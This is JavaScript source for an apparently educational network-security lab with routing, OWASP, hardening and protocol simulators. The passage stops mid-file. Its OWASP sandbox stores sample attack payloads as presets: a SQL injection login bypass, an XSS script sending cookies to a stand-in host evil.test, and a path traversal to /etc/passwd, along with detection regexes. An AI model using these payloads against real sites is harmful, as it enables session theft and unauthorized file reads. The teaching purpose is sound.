/**
 * NETLAB – Interactive Simulators for Stage 6 (WBS I & II)
 * 1. routing   (wbs1_net,  li=1): Static Route / OSPF Cost & Longest Prefix Match (LPM) Tracer
 * 2. owasp     (wbs1_ddos, li=1): OWASP SQLi / XSS / LFI Live Payload, Defense & WAF Log Lab
 * 3. hardening (wbs2_os,   li=0): Linux & Windows Server CIS Hardening Interactive Auditor
 * 4. protocols (wbs2_apps, li=0): DHCP (DORA) / DNS / HTTP / NTP Step-by-Step Packet Flow
 */
(function () {
    'use strict';

    function esc(s) {
        return String(s == null ? '' : s)
            .replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;');
    }

    // =========================================================================
    // 1. ROUTING SIMULATOR (Longest Prefix Match + AD + OSPF Cost)
    // =========================================================================
    function ipToInt(ip) {
        const p = String(ip).trim().split('.').map(Number);
        if (p.length !== 4 || p.some((n) => isNaN(n) || n < 0 || n > 255)) return null;
        return (((p[0] << 24) >>> 0) + (p[1] << 16) + (p[2] << 8) + p[3]) >>> 0;
    }

    function cidrMatch(ipInt, netStr) {
        const [net, plenStr] = netStr.split('/');
        const plen = Number(plenStr);
        const netInt = ipToInt(net);
        if (netInt === null) return false;
        const mask = plen === 0 ? 0 : (0xffffffff << (32 - plen)) >>> 0;
        return (ipInt & mask) === (netInt & mask);
    }

    function mountRouting(container) {
        const state = {
            dstIp: '10.10.20.55',
            topLinkDown: false,
            topLinkBw: 1000 // Mbps (Cost = 100/BW or 1000/BW, here RefBW = 1000 Mbps -> 1G=1, 100M=10)
        };

        const PRESETS = [
            { ip: '10.10.20.55', hint: 'LPM /26 thắng /24' },
            { ip: '10.10.20.200', hint: 'Khớp /24 (OSPF)' },
            { ip: '10.10.99.5', hint: 'Khớp /16 (Static AD=1)' },
            { ip: '8.8.8.8', hint: 'Default Route 0.0.0.0/0' }
        ];

        function buildRoutes() {
            const topCost = state.topLinkBw === 1000 ? 1 : 10;
            const botCost = 10; // 100 Mbps link
            const routes = [
                { id: 'r1', code: 'C', net: '10.10.10.0/24', plen: 24, ad: 0, metric: 0, nh: 'Directly connected', iface: 'Gi0/0', path: 'local', active: true },
                { id: 'r2', code: 'S', net: '10.10.20.0/26', plen: 26, ad: 1, metric: 0, nh: '172.16.1.2 (R2)', iface: 'Gi0/1', path: 'top', active: !state.topLinkDown },
                { id: 'r3', code: 'O', net: '10.10.20.0/24', plen: 24, ad: 110, metric: topCost + 1, nh: '172.16.1.2 (R2)', iface: 'Gi0/1', path: 'top', active: !state.topLinkDown },
                { id: 'r4', code: 'O', net: '10.10.20.0/24', plen: 24, ad: 110, metric: botCost + 1, nh: '172.16.2.2 (R3)', iface: 'Gi0/2', path: 'bot', active: true },
                { id: 'r5', code: 'S', net: '10.10.0.0/16', plen: 16, ad: 1, metric: 0, nh: '172.16.2.2 (R3)', iface: 'Gi0/2', path: 'bot', active: true },
                { id: 'r6', code: 'S*', net: '0.0.0.0/0', plen: 0, ad: 1, metric: 0, nh: '203.0.113.1 (ISP)', iface: 'Gi0/3', path: 'isp', active: true }
            ];
            return routes;
        }

        function lookup(ipStr, routes) {
            const ipInt = ipToInt(ipStr);
            if (ipInt === null) return { error: 'Địa chỉ IPv4 không hợp lệ (vd: 10.10.20.55)' };
            const active = routes.filter((r) => r.active && cidrMatch(ipInt, r.net));
            if (!active.length) return { winner: null, matches: [] };
            active.sort((a, b) => (b.plen - a.plen) || (a.ad - b.ad) || (a.metric - b.metric));
            const winner = active[0];
            let reason = `Khớp tiền tố dài nhất (Longest Prefix Match: /${winner.plen})`;
            if (active.length > 1 && active[1].plen === winner.plen) {
                if (active[1].ad !== winner.ad) reason += ` → cùng /${winner.plen}, chọn AD nhỏ hơn (${winner.ad} < ${active[1].ad})`;
                else reason += ` → cùng /${winner.plen} & AD=${winner.ad}, chọn OSPF Cost nhỏ hơn (${winner.metric} < ${active[1].metric})`;
            }
            return { winner, matches: active, reason };
        }

        function render() {
            const routes = buildRoutes();
            const res = lookup(state.dstIp, routes);
            const win = res.winner;
            const p = win ? win.path : '';
            const topCost = state.topLinkBw === 1000 ? 1 : 10;

            const svg = `<svg viewBox="0 0 720 190" class="w-full h-auto block select-none">
                <!-- R1 -> R2 (Top) -->
                <line x1="130" y1="95" x2="295" y2="42" stroke="${state.topLinkDown ? '#f43f5e' : (p === 'top' ? '#22d3ee' : '#334155')}" stroke-width="${p === 'top' ? 3.5 : 2}" stroke-dasharray="${state.topLinkDown ? '5,5' : (p === 'top' ? '8,5' : '')}" class="${p === 'top' && !state.topLinkDown ? 'ddos-flow' : ''}"/>
                <text x="200" y="54" font-family="JetBrains Mono,monospace" font-size="10" fill="${state.topLinkDown ? '#fda4af' : '#94a3b8'}" text-anchor="middle">${state.topLinkDown ? '✕ LINK DOWN' : `${state.topLinkBw}Mbps (Cost ${topCost})`}</text>

                <!-- R2 -> Server -->
                <line x1="405" y1="42" x2="575" y2="95" stroke="${state.topLinkDown ? '#334155' : (p === 'top' ? '#22d3ee' : '#334155')}" stroke-width="${p === 'top' ? 3.5 : 2}" stroke-dasharray="${p === 'top' ? '8,5' : ''}" class="${p === 'top' ? 'ddos-flow' : ''}"/>

                <!-- R1 -> R3 (Bottom) -->
                <line x1="130" y1="95" x2="295" y2="148" stroke="${p === 'bot' ? '#10b981' : '#334155'}" stroke-width="${p === 'bot' ? 3.5 : 2}" stroke-dasharray="${p === 'bot' ? '8,5' : ''}" class="${p === 'bot' ? 'ddos-flow' : ''}"/>
                <text x="200" y="140" font-family="JetBrains Mono,monospace" font-size="10" fill="#94a3b8" text-anchor="middle">100Mbps (Cost 10)</text>

                <!-- R3 -> Server -->
                <line x1="405" y1="148" x2="575" y2="95" stroke="${p === 'bot' ? '#10b981' : '#334155'}" stroke-width="${p === 'bot' ? 3.5 : 2}" stroke-dasharray="${p === 'bot' ? '8,5' : ''}" class="${p === 'bot' ? 'ddos-flow' : ''}"/>

                <!-- R1 -> ISP (Default) -->
                <line x1="75" y1="130" x2="75" y2="165" stroke="${p === 'isp' ? '#f59e0b' : '#334155'}" stroke-width="${p === 'isp' ? 3.5 : 1.8}"/>
                <text x="128" y="175" font-family="JetBrains Mono,monospace" font-size="10" fill="${p === 'isp' ? '#fbbf24' : '#64748b'}">0.0.0.0/0 → ISP</text>

                <!-- Nodes -->
                <rect x="20" y="65" width="110" height="60" rx="10" fill="#111c33" stroke="#38bdf8" stroke-width="2"/>
                <text x="75" y="90" text-anchor="middle" font-size="12" font-weight="800" fill="#f1f5f9">R1 (Core)</text>
                <text x="75" y="108" text-anchor="middle" font-family="JetBrains Mono,monospace" font-size="9.5" fill="#38bdf8">Lookup Router</text>

                <rect x="295" y="16" width="110" height="52" rx="10" fill="#111c33" stroke="${p === 'top' ? '#22d3ee' : '#334155'}" stroke-width="1.8"/>
                <text x="350" y="39" text-anchor="middle" font-size="11.5" font-weight="700" fill="#f1f5f9">R2 (Nhánh trên)</text>
                <text x="350" y="55" text-anchor="middle" font-family="JetBrains Mono,monospace" font-size="9.5" fill="#94a3b8">172.16.1.2</text>

                <rect x="295" y="122" width="110" height="52" rx="10" fill="#111c33" stroke="${p === 'bot' ? '#10b981' : '#334155'}" stroke-width="1.8"/>
                <text x="350" y="145" text-anchor="middle" font-size="11.5" font-weight="700" fill="#f1f5f9">R3 (Nhánh dưới)</text>
                <text x="350" y="161" text-anchor="middle" font-family="JetBrains Mono,monospace" font-size="9.5" fill="#94a3b8">172.16.2.2</text>

                <rect x="575" y="65" width="125" height="60" rx="10" fill="#111c33" stroke="${win ? '#10b981' : '#334155'}" stroke-width="2"/>
                <text x="637" y="90" text-anchor="middle" font-size="11.5" font-weight="700" fill="#f1f5f9">Target Subnet</text>
                <text x="637" y="108" text-anchor="middle" font-family="JetBrains Mono,monospace" font-size="9.5" fill="#34d399">10.10.20.0/24</text>
            </svg>`;

            const rows = routes.map((r) => {
                const isWin = win && win.id === r.id;
                const isMatch = res.matches && res.matches.some((m) => m.id === r.id);
                return `<tr class="${!r.active ? 'opacity-40 line-through' : ''} ${isWin ? 'bg-cyan-500/20 text-cyan-100 font-bold' : isMatch ? 'bg-slate-800/40 text-slate-200' : 'text-slate-400'}">
                    <td class="font-mono font-bold text-cyan-300">${r.code}</td>
                    <td class="font-mono">${r.net}</td>
                    <td class="font-mono text-center">[${r.ad}/${r.metric}]</td>
                    <td class="font-mono">${r.nh}</td>
                    <td class="font-mono">${r.iface}</td>
                    <td class="text-xs">${!r.active ? 'DOWN' : isWin ? '✅ CHỌN' : isMatch ? 'Khớp (thua)' : '—'}</td>
                </tr>`;
            }).join('');

            container.innerHTML = `
            <div class="rounded-2xl border border-cyan-500/35 bg-slate-950/80 p-4 space-y-3">
                <div class="flex flex-wrap items-center justify-between gap-2">
                    <div>
                        <div class="text-xs font-mono uppercase tracking-wider text-cyan-400 font-bold">🧭 Interactive Simulator · Tra bảng định tuyến (LPM, AD &amp; OSPF Cost)</div>
                        <div class="text-xs text-slate-400">Nhập IP đích hoặc bấm giả lập đứt cáp nhánh trên để xem R1 quyết định đẩy gói tin đi đường nào.</div>
                    </div>
                    <div class="flex flex-wrap gap-1.5">
                        <button type="button" class="text-xs px-2.5 py-1 rounded-lg border font-semibold ${state.topLinkDown ? 'bg-rose-500/20 text-rose-300 border-rose-500/50' : 'bg-slate-900 text-slate-300 border-slate-700'}" data-rt-act="toggle-down">
                            ${state.topLinkDown ? '🔌 Khôi phục link R1–R2' : '✂️ Giả lập đứt link R1–R2'}
                        </button>
                        <button type="button" class="btn-secondary text-xs py-1 px-2.5" data-rt-act="toggle-bw">
                            ⚡ R1–R2: ${state.topLinkBw} Mbps
                        </button>
                    </div>
                </div>

                <div class="flex flex-wrap items-center gap-2">
                    <label class="text-xs text-slate-300 font-semibold">IP Đích:</label>
                    <input id="rt-ip-in" type="text" value="${esc(state.dstIp)}" class="w-40 bg-slate-900 border border-slate-700 rounded-lg px-2.5 py-1 text-xs font-mono text-cyan-200 focus:outline-none focus:border-cyan-400" />
                    <div class="flex flex-wrap gap-1.5">
                        ${PRESETS.map((pr) => `<button type="button" class="text-[11px] px-2 py-1 rounded-md border ${state.dstIp === pr.ip ? 'bg-cyan-500/20 text-cyan-200 border-cyan-500/50' : 'bg-slate-900 text-slate-400 border-slate-800 hover:text-slate-200'}" data-rt-ip="${pr.ip}">${pr.ip} <span class="opacity-70">(${pr.hint})</span></button>`).join('')}
                    </div>
                </div>

                <div class="rounded-xl bg-[#090f1d] border border-slate-800 p-2">${svg}</div>

                ${res.error
                    ? `<div class="text-xs text-rose-300 bg-rose-950/40 border border-rose-500/40 rounded-lg px-3 py-2">⚠️ ${esc(res.error)}</div>`
                    : win
                        ? `<div class="text-xs text-emerald-200 bg-emerald-950/35 border border-emerald-500/40 rounded-lg px-3 py-2">🎯 <b>Quyết định của R1 cho ${esc(state.dstIp)}:</b> đẩy qua <code>${win.nh}</code> (${win.iface}) theo route <code>${win.code} ${win.net}</code> — ${esc(res.reason)}.</div>`
                        : `<div class="text-xs text-amber-300">Không có route khớp → gói tin bị Drop (ICMP Network Unreachable).</div>`
                }

                <div class="overflow-x-auto rounded-xl border border-slate-800">
                    <table class="w-full text-xs ddos-pkt-tbl">
                        <thead class="bg-slate-900 text-slate-400 text-left"><tr><th>Code</th><th>Network / Prefix</th><th class="text-center">[AD/Metric]</th><th>Next-Hop</th><th>Out</th><th>Kết quả</th></tr></thead>
                        <tbody>${rows}</tbody>
                    </table>
                </div>
            </div>`;
        }

        if (!container.dataset.rtBound) {
            container.dataset.rtBound = '1';
            container.addEventListener('click', (e) => {
                const ipBtn = e.target.closest('[data-rt-ip]');
                if (ipBtn) { state.dstIp = ipBtn.dataset.rtIp; render(); return; }
                const act = e.target.closest('[data-rt-act]');
                if (act) {
                    if (act.dataset.rtAct === 'toggle-down') state.topLinkDown = !state.topLinkDown;
                    if (act.dataset.rtAct === 'toggle-bw') state.topLinkBw = state.topLinkBw === 1000 ? 100 : 1000;
                    render();
                }
            });
            container.addEventListener('input', (e) => {
                if (e.target && e.target.id === 'rt-ip-in') {
                    state.dstIp = e.target.value;
                    render();
                    const inp = document.getElementById('rt-ip-in');
                    if (inp) { inp.focus(); inp.setSelectionRange(inp.value.length, inp.value.length); }
                }
            });
        }
        render();
    }

    // =========================================================================
    // 2. OWASP TOP 10 SIMULATOR (SQLi / XSS / LFI + Defense & WAF Logs)
    // =========================================================================
    function mountOwasp(container) {
        const MODES = {
            sqli: {
                label: '💉 SQL Injection',
                preset: "' OR 1=1 --",
                defenseName: 'Prepared Statements (Parameterized Query)',
                build(payload, safe) {
                    const req = `POST /api/login HTTP/1.1\nHost: shop.netlab.local\nContent-Type: application/x-www-form-urlencoded\n\nusername=${payload}&password=123`;
                    const isAtk = /('|--|\bor\b|union|select)/i.test(payload);
                    const backend = safe
                        ? `// Prepared Statement (An toàn):\nSELECT id, role FROM users WHERE username = ? AND pass = ?\n  Bind[1] = "${payload}" (chỉ coi là chuỗi dữ liệu thuần)\n  → Kết quả: 0 rows (Đăng nhập thất bại — không thể phá vỡ cú pháp SQL!)`
                        : `// Ghép chuỗi trực tiếp (LỖI NGHIÊM TRỌNG):\nSELECT id, role FROM users WHERE username = '${payload}' AND pass = '123'\n  → ${isAtk ? '🚨 BYPASS THÀNH CÔNG! Trả về row đầu tiên: { id: 1, username: "admin", role: "SUPERADMIN" }' : 'Thực thi truy vấn bình thường (0 rows).'}`;
                    const log = `198.51.100.22 - - [18/Dec/2026:18:40:12 +0700] "POST /api/login HTTP/1.1" ${safe && isAtk ? '403' : '200'} 412\n` +
                        (isAtk ? `[ModSecurity WAF] id "942100" SQL Injection Attack Detected via libinjection — Matched "${payload}" -> ${safe ? 'ACTION: BLOCKED (403)' : 'ACTION: DETECT-ONLY (LEAKED!)'}` : '[ModSecurity WAF] Clean request.');
                    return { req, backend, log, compromised: isAtk && !safe };
                }
            },
            xss: {
                label: '⚡ XSS (Cross-Site Scripting)',
                preset: `<script>fetch('https://evil.test/?c='+document.cookie)</script>`,
                defenseName: 'HTML Output Encoding + HttpOnly Cookie + CSP',
                build(payload, safe) {
                    const req = `GET /search?q=${encodeURIComponent(payload)} HTTP/1.1\nHost: portal.netlab.local\nCookie: session=eyJhbGci...`;
                    const isAtk = /(<script|onerror|onload|javascript:)/i.test(payload);
                    const backend = safe
                        ? `// Output Encoded + CSP: script-src 'self' + Cookie HttpOnly:\n<p>Kết quả cho: ${esc(payload)}</p>\n  → Trình duyệt chỉ hiển thị chữ thuần, KHÔNG thực thi JS và JS không đọc được HttpOnly cookie!`
                        : `// In thẳng vào DOM (LỖI NGHIÊM TRỌNG):\n<p>Kết quả cho: ${payload}</p>\n  → ${isAtk ? '🚨 SCRIPT THỰC THI TRONG TRÌNH DUYỆT NẠN NHÂN! Đánh cắp Cookie phiên đăng nhập gửi về https://evil.test/' : 'Hiển thị chuỗi bình thường.'}`;
                    const log = `198.51.100.35 - - [18/Dec/2026:18:41:03 +0700] "GET /search?q=${encodeURIComponent(payload)} HTTP/1.1" ${safe && isAtk ? '403' : '200'} 1820\n` +
                        (isAtk ? `[ModSecurity WAF] id "941100" XSS Attack Detected via libinjection -> ${safe ? 'ACTION: BLOCKED (403)' : 'ACTION: BYPASSED (COOKIE STOLEN!)'}` : '[ModSecurity WAF] Clean request.');
                    return { req, backend, log, compromised: isAtk && !safe };
                }
            },
            lfi: {
                label: '📂 LFI / Path Traversal',
                preset: '../../../../etc/passwd',
                defenseName: 'Strict Allowlist + chroot / basename()',
                build(payload, safe) {
                    const req = `GET /download?file=${payload} HTTP/1.1\nHost: docs.netlab.local`;
                    const isAtk = /(\.\.\/|\.\.\\|\/etc\/passwd|win\.ini)/i.test(payload);
                    const backend = safe
                        ? `// Kiểm tra Allowlist (An toàn):\nconst ALLOWED = { guide: 'guide.pdf', policy: 'policy.pdf' };\nif (!ALLOWED[file]) return 400 Bad Request;\n  → Chặn hoàn toàn đường dẫn "${payload}"!`
                        : `// Nối đường dẫn trực tiếp (LỖI NGHIÊM TRỌNG):\nfs.readFile('/var/www/uploads/' + '${payload}')\n  → ${isAtk ? '🚨 ĐỌC TRÁI PHÉP FILE HỆ THỐNG:\nroot:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin' : 'Đọc file trong thư mục uploads.'}`;
                    const log = `198.51.100.49 - - [18/Dec/2026:18:42:19 +0700] "GET /download?file=${payload} HTTP/1.1" ${safe && isAtk ? '403' : '200'} ${isAtk && !safe ? '2418' : '128'}\n` +
                        (isAtk ? `[ModSecurity WAF] id "930100" Path Traversal Attack (/../) -> ${safe ? 'ACTION: BLOCKED (403)' : 'ACTION: FILE LEAKED (/etc/passwd)!'}` : '[ModSecurity WAF] Clean request.');
                    return { req, backend, log, compromised: isAtk && !safe };
                }
            }
        };

        const state = { mode: 'sqli', payload: MODES.sqli.preset, safe: false };

        function render() {
            const m = MODES[state.mode];
            const out = m.build(state.payload, state.safe);
            container.innerHTML = `
            <div class="rounded-2xl border border-violet-500/35 bg-slate-950/80 p-4 space-y-3">
                <div class="flex flex-wrap items-center justify-between gap-2">
                    <div>
                        <div class="text-xs font-mono uppercase tracking-wider text-violet-300 font-bold">🧪 Interactive Sandbox · OWASP Top 10 (Request → Backend → WAF Log)</div>
                        <div class="text-xs text-slate-400">Thử thay đổi payload tấn công và bật/tắt cơ chế phòng thủ để thấy sự khác biệt ở tầng Backend và Nginx/WAF Log.</div>
                    </div>
                    <button type="button" class="text-xs py-1 px-3 rounded-lg font-bold border ${state.safe ? 'bg-emerald-500/20 text-emerald-300 border-emerald-500/50' : 'bg-rose-500/15 text-rose-300 border-rose-500/45'}" data-ow-act="toggle-safe">
                        ${state.safe ? '🛡️ Trạng thái: ĐÃ VÁ (' + m.defenseName.split(' ')[0] + ')' : '⚠️ Trạng thái: CHƯA VÁ (Vulnerable)'}
                    </button>
                </div>

                <div class="flex flex-wrap gap-1.5">
                    ${Object.entries(MODES).map(([k, v]) => `<button type="button" class="ddos-sc-btn ${state.mode === k ? 'active' : ''}" data-ow-mode="${k}">${v.label}</button>`).join('')}
                </div>

                <div class="flex flex-wrap items-center gap-2">
                    <label class="text-xs font-semibold text-slate-300">Payload:</label>
                    <input id="ow-payload-in" type="text" value="${esc(state.payload)}" class="flex-1 min-w-[220px] bg-slate-900 border border-slate-700 rounded-lg px-2.5 py-1.5 text-xs font-mono text-amber-200 focus:outline-none focus:border-cyan-400" />
                    <button type="button" class="btn-secondary text-[11px] py-1 px-2.5" data-ow-act="reset">⚡ Nạp payload mẫu</button>
                </div>

                <div class="grid grid-cols-1 lg:grid-cols-2 gap-3">
                    <div class="rounded-xl border border-slate-800 bg-[#070d19] p-3 space-y-1">
                        <div class="text-[11px] font-mono uppercase text-cyan-400 font-bold">1. HTTP Request gửi lên Server</div>
                        <pre class="text-[11.5px] font-mono text-slate-200 whitespace-pre-wrap break-all">${esc(out.req)}</pre>
                    </div>
                    <div class="rounded-xl border ${out.compromised ? 'border-rose-500/50 bg-rose-950/20' : 'border-emerald-500/40 bg-emerald-950/15'} p-3 space-y-1">
                        <div class="text-[11px] font-mono uppercase ${out.compromised ? 'text-rose-300' : 'text-emerald-300'} font-bold">2. Xử lý tại Backend (${state.safe ? esc(m.defenseName) : 'Code dính lỗ hổng'})</div>
                        <pre class="text-[11.5px] font-mono text-slate-100 whitespace-pre-wrap break-all">${esc(out.backend)}</pre>
                    </div>
                </div>

                <div class="rounded-xl border border-slate-800 bg-[#060b14] p-3 space-y-1">
                    <div class="text-[11px] font-mono uppercase text-amber-300 font-bold">3. Nginx Access Log &amp; ModSecurity WAF Alert</div>
                    <pre class="text-[11.5px] font-mono text-emerald-300 whitespace-pre-wrap break-all">${esc(out.log)}</pre>
                </div>
            </div>`;
        }

        if (!container.dataset.owBound) {
            container.dataset.owBound = '1';
            container.addEventListener('click', (e) => {
                const mBtn = e.target.closest('[data-ow-mode]');
                if (mBtn) { state.mode = mBtn.dataset.owMode; state.payload = MODES[state.mode].preset; render(); return; }
                const act = e.target.closest('[data-ow-act]');
                if (act) {
                    if (act.dataset.owAct === 'toggle-safe') state.safe = !state.safe;
                    if (act.dataset.owAct === 'reset') state.payload = MODES[state.mode].preset;
                    render();
                }
            });
            container.addEventListener('input', (e) => {
                if (e.target && e.target.id === 'ow-payload-in') {
                    state.payload = e.target.value;
                    render();
                    const inp = document.getElementById('ow-payload-in');
                    if (inp) { inp.focus(); inp.setSelectionRange(inp.value.length, inp.value.length); }
                }
            });
        }
        render();
    }

    // =========================================================================
    // 3. OS HARDENING AUDITOR (Linux & Windows Server CIS Checklist)
    // =========================================================================
    function mountHardening(container) {
        const CHECKS = {
            linux: [
                { id: 'l1', title: 'Cấm đăng nhập SSH trực tiếp bằng root', bad: 'PermitRootLogin yes', good: 'PermitRootLogin no', cmd: "sed -i 's/^PermitRootLogin.*/PermitRootLogin no/' /etc/ssh/sshd_config && systemctl reload sshd", risk: 'Critical' },
                { id: 'l2', title: 'Tắt mật khẩu SSH, chỉ dùng SSH Key', bad: 'PasswordAuthentication yes', good: 'PasswordAuthentication no', cmd: "sed -i 's/^PasswordAuthentication.*/PasswordAuthentication no/' /etc/ssh/sshd_config", risk: 'High' },
                { id: 'l3', title: 'Bật TCP SYN Cookies chống SYN Flood', bad: 'net.ipv4.tcp_syncookies = 0', good: 'net.ipv4.tcp_syncookies = 1', cmd: 'sysctl -w net.ipv4.tcp_syncookies=1', risk: 'High' },
                { id: 'l4', title: 'Bật Firewall mặc định chặn chiều vào (Default Deny)', bad: 'ufw status: inactive', good: 'ufw default deny incoming; allow 22,443/tcp', cmd: 'ufw default deny incoming && ufw allow 22/tcp && ufw allow 443/tcp && ufw --force enable', risk: 'Critical' }
            ],
            windows: [
                { id: 'w1', title: 'Tắt giao thức SMBv1 (chống WannaCry / EternalBlue)', bad: 'EnableSMB1Protocol : True', good: 'EnableSMB1Protocol : False', cmd: 'Set-SmbServerConfiguration -EnableSMB1Protocol $false -Force', risk: 'Critical' },
                { id: 'w2', title: 'Bắt buộc Network Level Authentication (NLA) cho RDP', bad: 'UserAuthentication = 0 (Off)', good: 'UserAuthentication = 1 (NLA Required)', cmd: 'Set-ItemProperty "HKLM:\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server\\WinStations\\RDP-Tcp" -Name UserAuthentication -Value 1', risk: 'High' },
                { id: 'w3', title: 'Bật Windows Defender Firewall trên cả 3 Profile', bad: 'Domain/Private/Public: OFF', good: 'Domain/Private/Public: ON', cmd: 'Set-NetFirewallProfile -Profile Domain,Public,Private -Enabled True', risk: 'Critical' },
                { id: 'w4', title: 'Bật Audit Logon Events (Event ID 4624/4625)', bad: 'Audit Logon: No Auditing', good: 'Audit Logon: Success and Failure', cmd: 'auditpol /set /subcategory:"Logon" /success:enable /failure:enable', risk: 'Medium' }
            ]
        };

        const state = { os: 'linux', fixed: {} };

        function render() {
            const list = CHECKS[state.os];
            const done = list.filter((c) => state.fixed[c.id]).length;
            const score = Math.round((done / list.length) * 100);
            const scoreCls = score === 100 ? 'text-emerald-300' : score >= 50 ? 'text-amber-300' : 'text-rose-400';

            container.innerHTML = `
            <div class="rounded-2xl border border-emerald-500/35 bg-slate-950/80 p-4 space-y-3">
                <div class="flex flex-wrap items-center justify-between gap-2">
                    <div>
                        <div class="text-xs font-mono uppercase tracking-wider text-emerald-300 font-bold">🛡️ Interactive Auditor · CIS Hardening Linux &amp; Windows Server</div>
                        <div class="text-xs text-slate-400">Bấm "🔧 Vá cấu hình" trên từng mục lỗi để xem lệnh thực thi thực tế và nâng điểm an toàn máy chủ lên 100%.</div>
                    </div>
                    <div class="flex items-center gap-2">
                        <span class="font-mono text-sm font-extrabold ${scoreCls}">CIS Score: ${score}%</span>
                        <button type="button" class="btn-secondary text-xs py-1 px-2.5" data-hd-act="reset">↺ Reset</button>
                    </div>
                </div>

                <div class="flex items-center gap-1.5">
                    <button type="button" class="ddos-sc-btn ${state.os === 'linux' ? 'active' : ''}" data-hd-os="linux">🐧 Linux Server</button>
                    <button type="button" class="ddos-sc-btn ${state.os === 'windows' ? 'active' : ''}" data-hd-os="windows">🪟 Windows Server</button>
                </div>

                <div class="h-2 rounded-full bg-slate-800 overflow-hidden">
                    <div class="h-full ${score === 100 ? 'bg-emerald-400' : score >= 50 ? 'bg-amber-400' : 'bg-rose-500'} transition-all" style="width:${score}%"></div>
                </div>

                <div class="space-y-2">
                    ${list.map((c) => {
                        const ok = !!state.fixed[c.id];
                        return `<div class="rounded-xl border ${ok ? 'border-emerald-500/40 bg-emerald-950/15' : 'border-slate-800 bg-slate-900/60'} p-3 space-y-1.5">
                            <div class="flex flex-wrap items-center justify-between gap-2">
                                <div class="text-xs sm:text-sm font-bold text-slate-100">${ok ? '✅' : '⚠️'} ${esc(c.title)} <span class="text-[10px] font-mono px-1.5 py-0.5 rounded bg-slate-800 text-amber-300 ml-1">${c.risk}</span></div>
                                <button type="button" class="text-xs px-2.5 py-1 rounded-lg font-bold border ${ok ? 'bg-slate-800 text-slate-300 border-slate-700' : 'bg-cyan-500/20 text-cyan-200 border-cyan-500/50 hover:bg-cyan-500/30'}" data-hd-fix="${c.id}">
                                    ${ok ? 'Hoàn tác' : '🔧 Vá cấu hình'}
                                </button>
                            </div>
                            <div class="text-[11.5px] font-mono ${ok ? 'text-emerald-300' : 'text-rose-300'}">${ok ? '✓ Config: ' + esc(c.good) : '✗ Đang lỗi: ' + esc(c.bad)}</div>
                            ${ok ? `<div class="text-[11px] font-mono text-cyan-300 bg-slate-950/80 border border-slate-800 rounded px-2 py-1">$ ${esc(c.cmd)}</div>` : ''}
                        </div>`;
                    }).join('')}
                </div>
            </div>`;
        }

        if (!container.dataset.hdBound) {
            container.dataset.hdBound = '1';
            container.addEventListener('click', (e) => {
                const osEl = e.target.closest('[data-hd-os]');
                if (osEl) { state.os = osEl.dataset.hdOs; render(); return; }
                const fixEl = e.target.closest('[data-hd-fix]');
                if (fixEl) { const id = fixEl.dataset.hdFix; state.fixed[id] = !state.fixed[id]; render(); return; }
                const act = e.target.closest('[data-hd-act]');
                if (act && act.dataset.hdAct === 'reset') { state.fixed = {}; render(); }
            });
        }
        render();
    }

    // =========================================================================
    // 4. PROTOCOL FLOW SIMULATOR (DHCP DORA / DNS / HTTP / NTP)
    // =========================================================================
    function mountProtocols(container) {
        const PROTOS = {
            dhcp: {
                label: '📡 DHCP (DORA · UDP 67/68)',
                left: 'Client (0.0.0.0)', right: 'DHCP Server (10.0.0.1)',
                steps: [
                    { dir: 'R', name: '1. DHCP Discover', detail: 'Broadcast 255.255.255.255 · UDP 68 → 67 — "Có DHCP server nào ở đây không?"', tshark: '0.0000 0.0.0.0 -> 255.255.255.255 DHCP 342 DHCP Discover - Transaction ID 0x1a2b' },
                    { dir: 'L', name: '2. DHCP Offer', detail: 'UDP 67 → 68 — Server đề nghị IP 10.0.0.50/24, GW 10.0.0.1, DNS 8.8.8.8, Lease 24h', tshark: '0.0021 10.0.0.1 -> 255.255.255.255 DHCP 342 DHCP Offer (Your IP: 10.0.0.50)' },
                    { dir: 'R', name: '3. DHCP Request', detail: 'Broadcast UDP 68 → 67 — Client xác nhận chọn IP 10.0.0.50 từ server 10.0.0.1', tshark: '0.0034 0.0.0.0 -> 255.255.255.255 DHCP 342 DHCP Request (Requested IP: 10.0.0.50)' },
                    { dir: 'L', name: '4. DHCP ACK', detail: 'UDP 67 → 68 — Server chốt cấp phát chính thức; Client gắn IP vào card mạng!', tshark: '0.0052 10.0.0.1 -> 10.0.0.50       DHCP 342 DHCP ACK (Lease Time: 86400s)' }
                ]
            },
            dns: {
                label: '🌐 DNS (UDP/TCP 53)',
                left: 'Client (10.0.0.50)', right: 'DNS Resolver (8.8.8.8)',
                steps: [
                    { dir: 'R', name: '1. DNS Standard Query', detail: 'UDP 54120 → 53 — Hỏi bản ghi A của netlab.edu.vn (RD=1: Recursive Desired)', tshark: '0.0000 10.0.0.50 -> 8.8.8.8 DNS 76 Standard query 0x9f12 A netlab.edu.vn' },
                    { dir: 'L', name: '2. DNS Query Response', detail: 'UDP 53 → 54120 — Trả IP 185.199.108.153 kèm TTL=300s (Cache trong 5 phút)', tshark: '0.0148 8.8.8.8 -> 10.0.0.50 DNS 92 Standard query response 0x9f12 A 185.199.108.153' }
                ]
            },
            http: {
                label: '🌍 HTTP (TCP 80/443)',
                left: 'Browser (10.0.0.50)', right: 'Nginx Web (10.10.20.10:80)',
                steps: [
                    { dir: 'R', name: '1. TCP SYN', detail: 'TCP 51200 → 80 [SYN] Seq=0 — Mở kết nối 3 bước', tshark: '0.0000 10.0.0.50 -> 10.10.20.10 TCP 60 51200 -> 80 [SYN] Seq=0 Win=64240' },
                    { dir: 'L', name: '2. TCP SYN, ACK', detail: 'TCP 80 → 51200 [SYN, ACK] Seq=0 Ack=1 — Server đồng ý mở phiên', tshark: '0.0012 10.10.20.10 -> 10.0.0.50 TCP 60 80 -> 51200 [SYN, ACK] Seq=0 Ack=1' },
                    { dir: 'R', name: '3. TCP ACK + HTTP GET', detail: 'Hoàn tất bắt tay 3 bước & gửi GET /index.html HTTP/1.1', tshark: '0.0020 10.0.0.50 -> 10.10.20.10 HTTP 164 GET /index.html HTTP/1.1' },
                    { dir: 'L', name: '4. HTTP 200 OK', detail: 'Server trả mã 200 OK kèm Content-Type: text/html và nội dung trang', tshark: '0.0065 10.10.20.10 -> 10.0.0.50 HTTP 1420 HTTP/1.1 200 OK (text/html)' }
                ]
            },
            ntp: {
                label: '⏰ NTP (UDP 123)',
                left: 'Linux Host (10.0.0.50)', right: 'NTP Stratum 1 (pool.ntp.org)',
                steps: [
